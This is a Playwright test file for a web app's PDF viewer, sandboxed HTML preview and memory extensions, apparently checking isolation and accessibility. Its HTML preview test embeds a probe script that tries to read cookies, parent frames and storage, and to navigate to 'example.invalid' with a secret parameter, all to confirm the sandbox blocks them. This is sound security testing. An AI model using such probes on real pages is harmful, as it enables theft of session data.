// The default extensions in a real browser (phase 7): the PDF viewer, the
// HTML preview and the memory. The development server installs them from
// dist/extensions; its fake model calls memory_recall on "souvenir" and
// answers "contexte" with what the extensions added to its instructions.

import AxeBuilder from "@axe-core/playwright";
import { expect, test, type Page } from "@playwright/test";
import { base, conversation, createWorkspace, fileRow, saveStatus, send, session, signIn } from "./helpers";

/** A PDF of two pages with one line of text each, with a valid xref table. */
function pdf(lines: string[]): Buffer {
  const objects: string[] = [];
  const kids = lines.map((_, i) => `${4 + i * 2} 0 R`).join(" ");
  objects.push("<< /Type /Catalog /Pages 2 0 R >>");
  objects.push(`<< /Type /Pages /Kids [${kids}] /Count ${lines.length} >>`);
  objects.push("<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>");
  for (const [i, line] of lines.entries()) {
    const stream = `BT /F1 24 Tf 72 700 Td (${line}) Tj ET`;
    objects.push(`<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Resources << /Font << /F1 3 0 R >> >> /Contents ${5 + i * 2} 0 R >>`);
    objects.push(`<< /Length ${stream.length} >>\nstream\n${stream}\nendstream`);
  }
  let out = "%PDF-1.4\n";
  const offsets: number[] = [];
  for (const [i, object] of objects.entries()) {
    offsets.push(out.length);
    out += `${i + 1} 0 obj\n${object}\nendobj\n`;
  }
  const xref = out.length;
  out += `xref\n0 ${objects.length + 1}\n0000000000 65535 f \n`;
  for (const offset of offsets) out += `${String(offset).padStart(10, "0")} 00000 n \n`;
  out += `trailer\n<< /Size ${objects.length + 1} /Root 1 0 R >>\nstartxref\n${xref}\n%%EOF\n`;
  return Buffer.from(out, "latin1");
}

/** Records the requests that leave the instance. */
function outside(page: Page): string[] {
  const urls: string[] = [];
  page.on("request", (request) => {
    const url = request.url();
    if (!url.startsWith(base()) && !url.startsWith("data:") && !url.startsWith("blob:") && !url.startsWith("about:")) urls.push(url);
  });
  return urls;
}

/** No serious or critical accessibility violation, frames included, in both themes. */
async function accessible(page: Page) {
  for (const colorScheme of ["light", "dark"] as const) {
    await page.emulateMedia({ colorScheme });
    const results = await new AxeBuilder({ page }).withTags(["wcag2a", "wcag2aa", "wcag21a", "wcag21aa", "wcag22aa"]).analyze();
    const blocking = results.violations.filter((v) => v.impact === "serious" || v.impact === "critical");
    expect(blocking.map((v) => `${colorScheme} ${v.id}: ${v.nodes.map((n) => JSON.stringify(n.target)).join(" ")}`)).toEqual([]);
  }
  await page.emulateMedia({ colorScheme: "light" });
}

async function turnDone(page: Page, id: string) {
  await expect.poll(async () => (await session(page, id)).turn?.status ?? "done").toBe("done");
}

test("PDF: an uploaded document shows page by page, without network (X-01)", async ({ page }) => {
  const errors: string[] = [];
  page.on("pageerror", (err) => errors.push(err.message));
  await signIn(page);
  await createWorkspace(page, { name: `PDF ${Date.now()}` });
  const away = outside(page);

  await page.locator('input[type="file"]').setInputFiles([{ name: "doc.pdf", mimeType: "application/pdf", buffer: pdf(["Bonjour PDF", "Seconde page"]) }]);
  await fileRow(page, "doc.pdf").click();

  await expect(page.locator('iframe[title="PDF : doc.pdf"]')).toHaveAttribute("sandbox", "allow-scripts");
  const viewer = page.frameLocator('iframe[title="PDF : doc.pdf"]');
  const first = viewer.getByRole("group", { name: "Page 1", exact: true });
  await expect(first.locator("canvas")).toBeVisible();
  await expect(first).toContainText("Bonjour PDF");
  await expect(viewer.getByRole("group", { name: "Commandes du lecteur" })).toContainText("2");
  // The canvas is painted: some pixel is not the white of the page.
  await expect
    .poll(() =>
      first.locator("canvas").evaluate((canvas: HTMLCanvasElement) => {
        const data = canvas.getContext("2d")!.getImageData(0, 0, canvas.width, canvas.height).data;
        for (let i = 0; i < data.length; i += 4) if (data[i]! < 128) return true;
        return false;
      }),
    )
    .toBe(true);

  await viewer.getByRole("button", { name: "Page suivante" }).click();
  await expect(viewer.getByRole("group", { name: "Page 2", exact: true })).toContainText("Seconde page");
  await viewer.getByRole("button", { name: "Zoom avant" }).click();
  await expect(viewer.getByRole("button", { name: "Ajuster à la largeur" })).toHaveAttribute("aria-pressed", "false");

  // The agent reads it with pdf_read, in the hidden frame of the extension.
  const id = new URL(page.url()).pathname.split("/").pop()!;
  await send(page, "donne-moi le texte du pdf");
  await expect
    .poll(async () => (await session(page, id)).messages.find((m: any) => m.role === "tool" && m.tool_name === "pdf_read")?.content ?? "")
    .toMatch(/^doc\.pdf: 2 page\(s\)\.[\s\S]*## Page 1\n\nBonjour PDF[\s\S]*## Page 2\n\nSeconde page[\s\S]*## Colours/);
  await turnDone(page, id);

  await accessible(page);
  // The file that is not text has no note asking to download it.
  await expect(page.getByText("Ce fichier n'est pas du texte")).toHaveCount(0);
  expect(away).toEqual([]);
  expect(errors).toEqual([]);
});

const PAGE = `<!doctype html>
<html lang="fr"><head><meta charset="utf-8"><title>Page</title>
<link rel="stylesheet" href="css/style.css"></head>
<body><h1 id="titre">Page du workspace</h1>
<img id="logo" src="logo.svg" alt="Logo">
<p id="out">sans script</p><p id="probe"></p>
<a id="suite" href="autre.html">Suite</a>
<button id="fuite" type="button">Sortir</button>
<script>document.getElementById("probe").dataset.inline = "ok";</script>
<script src="app.js"></script></body></html>
`;

const SCRIPT = `document.getElementById("out").textContent = "version 1";
const probe = document.getElementById("probe");
let cookie = "refusé"; try { cookie = "cookie:" + document.cookie; } catch {}
let parent = "refusé"; try { parent = "parent:" + window.parent.document.title; } catch {}
let above = "refusé"; try { above = "top:" + window.top.document.title; } catch {}
let storage = "refusé"; try { localStorage.setItem("a", "b"); storage = "stockage"; } catch {}
fetch("app.js").then(() => "fetch ok", () => "fetch refusé").then((net) => {
  probe.textContent = [cookie, parent, above, storage, net, "origine:" + self.origin].join(" | ");
});
document.getElementById("fuite").onclick = () => { location.href = "https://example.invalid/?secret=1"; };
`;

test("HTML: a page loads the other files of the workspace, isolated, and follows the agent (X-02, X-03)", async ({ page }) => {
  const errors: string[] = [];
  page.on("pageerror", (err) => errors.push(err.message));
  await signIn(page);
  const id = await createWorkspace(page, { name: `HTML ${Date.now()}` });
  const away = outside(page);

  await send(page, "shell: mkdir css && echo 'h1 { color: rgb(1, 2, 3); }' > css/style.css");
  await turnDone(page, id);
  await page.locator('input[type="file"]').setInputFiles([
    { name: "index.html", mimeType: "text/html", buffer: Buffer.from(PAGE) },
    { name: "autre.html", mimeType: "text/html", buffer: Buffer.from('<!doctype html><title>Autre</title><h1 id="titre">Autre page</h1>') },
    { name: "app.js", mimeType: "text/javascript", buffer: Buffer.from(SCRIPT) },
    { name: "logo.svg", mimeType: "image/svg+xml", buffer: Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" width="40" height="20"><rect width="40" height="20" fill="#2563eb"/></svg>') },
  ]);
  await expect.poll(async () => Object.keys((await session(page, id)).manifest)).toEqual(expect.arrayContaining(["index.html", "app.js", "logo.svg", "css/style.css"]));
  await fileRow(page, "index.html").click();

  const outer = page.frameLocator('iframe[title="Aperçu : index.html"]');
  await expect(outer.locator("iframe")).toHaveAttribute("sandbox", "allow-scripts");
  const inner = outer.frameLocator("iframe");
  await expect(inner.locator("#out")).toHaveText("version 1");
  await expect(inner.locator("#probe")).toHaveAttribute("data-inline", "ok");
  expect(await inner.locator("#titre").evaluate((el) => getComputedStyle(el).color)).toBe("rgb(1, 2, 3)");
  expect(await inner.locator("#logo").evaluate((img: HTMLImageElement) => img.naturalWidth)).toBe(40);
  // No cookie, no parent, no storage, no network, no origin.
  await expect(inner.locator("#probe")).toHaveText("refusé | refusé | refusé | refusé | fetch refusé | origine:null");

  await accessible(page);
  // A relative link stays in the preview.
  await inner.locator("#suite").click();
  await expect(inner.locator("#titre")).toHaveText("Autre page");
  await outer.getByRole("button", { name: "Recharger" }).click();
  await expect(inner.locator("#out")).toHaveText("version 1");

  // The agent changes the script: the preview follows the published revision.
  await send(page, "lis app.js");
  await expect.poll(async () => (await session(page, id)).messages.filter((m: any) => m.tool_name === "read_file").length).toBe(1);
  await turnDone(page, id);
  await send(page, `shell: echo 'document.getElementById("out").textContent = "version 2";' > app.js`);
  await expect(inner.locator("#out")).toHaveText("version 2");

  // The source stays one click away, and the preview comes back.
  await page.getByRole("button", { name: "Source", exact: true }).click();
  await expect(page.getByLabel("Contenu de index.html")).toHaveValue(/Page du workspace/);
  await page.getByRole("button", { name: "Aperçu", exact: true }).click();
  await expect(inner.locator("#out")).toHaveText("version 2");

  // A page cannot leave the instance, even by navigating itself.
  await send(page, "lis app.js");
  await expect.poll(async () => (await session(page, id)).messages.filter((m: any) => m.tool_name === "read_file").length).toBe(2);
  await turnDone(page, id);
  await send(page, `shell: echo 'document.getElementById("out").textContent = "version 3"; document.getElementById("fuite").onclick = () => { location.href = "https://example.invalid/?secret=1"; };' > app.js`);
  await expect(inner.locator("#out")).toHaveText("version 3");
  await inner.locator("#fuite").click();
  await page.waitForTimeout(500);
  expect(away).toEqual([]);

  // The address of the preview needs no cookie, and a made-up token gets nothing.
  const src = await outer.locator("iframe").getAttribute("src");
  expect(src).toMatch(/^\/preview\/[\w-]{40,}\//);
  const anonymous = await page.request.fetch(base() + src!.split("?")[0], { headers: { Cookie: "" } });
  expect(anonymous.headers()["content-security-policy"]).toContain("sandbox allow-scripts");
  expect(anonymous.headers()["content-security-policy"]).toContain("connect-src 'none'");
  expect((await page.request.get(`${base()}/preview/${"A".repeat(43)}/index.html`)).status()).toBe(404);
  expect(errors).toEqual([]);
});

test("memory: the index reaches the model, recall ranks, the panel lists (X-04)", async ({ page }) => {
  const errors: string[] = [];
  page.on("pageerror", (err) => errors.push(err.message));
  await signIn(page);
  const id = await createWorkspace(page, { name: `Mémoire ${Date.now()}` });

  const lines = (file: string, ...content: string[]) => `{ ${content.map((line) => `echo '${line}'`).join("; ")}; } > ${file}`;
  await send(
    page,
    "shell: mkdir memory && " +
      lines("memory/deploiement.md", "---", "name: Déploiement", "description: Comment livrer en production", "type: project", "---", "La production se déploie le jeudi, après la recette.") +
      " && " +
      lines("memory/ton.md", "---", "name: Ton des réponses", "description: Style attendu par la personne", "type: user", "---", "Réponses courtes, sans emphase.") +
      " && " +
      lines("MEMORY.md", "- [Déploiement](memory/deploiement.md) — livraison du jeudi", "- [Ton des réponses](memory/ton.md) — réponses courtes"),
  );
  await turnDone(page, id);
  await expect.poll(async () => Object.keys((await session(page, id)).manifest)).toEqual(expect.arrayContaining(["MEMORY.md", "memory/ton.md"]));

  // The instructions of the next request hold the index.
  await send(page, "contexte");
  const log = conversation(page);
  await expect(log).toContainText("Extension memory");
  await expect(log).toContainText("livraison du jeudi");
  await expect(log).toContainText("memory_recall");
  await turnDone(page, id);

  // Recall gives the relevant memory in full, the other in one line.
  await send(page, "un souvenir, s'il te plaît");
  await expect.poll(async () => (await session(page, id)).messages.filter((m: any) => m.role === "tool" && m.tool_name === "memory_recall").length).toBe(1);
  const result = (await session(page, id)).messages.find((m: any) => m.role === "tool" && m.tool_name === "memory_recall");
  expect(result.content).toContain("La production se déploie le jeudi");
  expect(result.content).toContain("memory/deploiement.md");
  expect(result.content).not.toContain("Réponses courtes, sans emphase.");
  expect(result.content).toContain("memory/ton.md [user] — Ton des réponses");

  // The panel lists the memories and searches them.
  await page.getByRole("button", { name: "Extensions" }).click();
  const panel = page.frameLocator('iframe[title="Mémoire (Mémoire)"]');
  await expect(panel.getByText("Déploiement", { exact: true })).toBeVisible();
  await expect(panel.getByText("Ton des réponses", { exact: true })).toBeVisible();
  await accessible(page);
  await expect(saveStatus(page)).toHaveText(/Enregistré/);
  expect(errors).toEqual([]);
});
